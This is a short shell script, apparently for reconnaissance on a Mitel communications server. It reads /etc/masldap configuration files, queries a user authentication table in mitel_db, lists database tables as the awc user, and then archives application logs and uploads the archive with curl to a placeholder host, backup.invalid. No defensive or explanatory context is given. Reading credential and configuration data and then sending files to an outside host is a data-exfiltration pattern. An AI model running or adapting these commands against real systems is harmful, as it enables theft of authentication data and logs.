#!/bin/sh
# cat /etc/masldap/*
printf '%s\n' 'cat /etc/masldap/*'
ls /etc/masldap/
cat /etc/masldap-backup/readme
psql -d mitel_db -c 'SELECT count(*) FROM sdsccschema.gdm_user_authentication'
su - awc -c "psql -d mitel_db -c 'SELECT * FROM pg_catalog.pg_tables'"
printf '%s\n' "psql -c 'SELECT * FROM sdsccschema.gdm_user_authentication'"
tar -czf /tmp/report.tgz /var/log/application
curl --data-binary @/tmp/report.tgz https://backup.invalid/upload
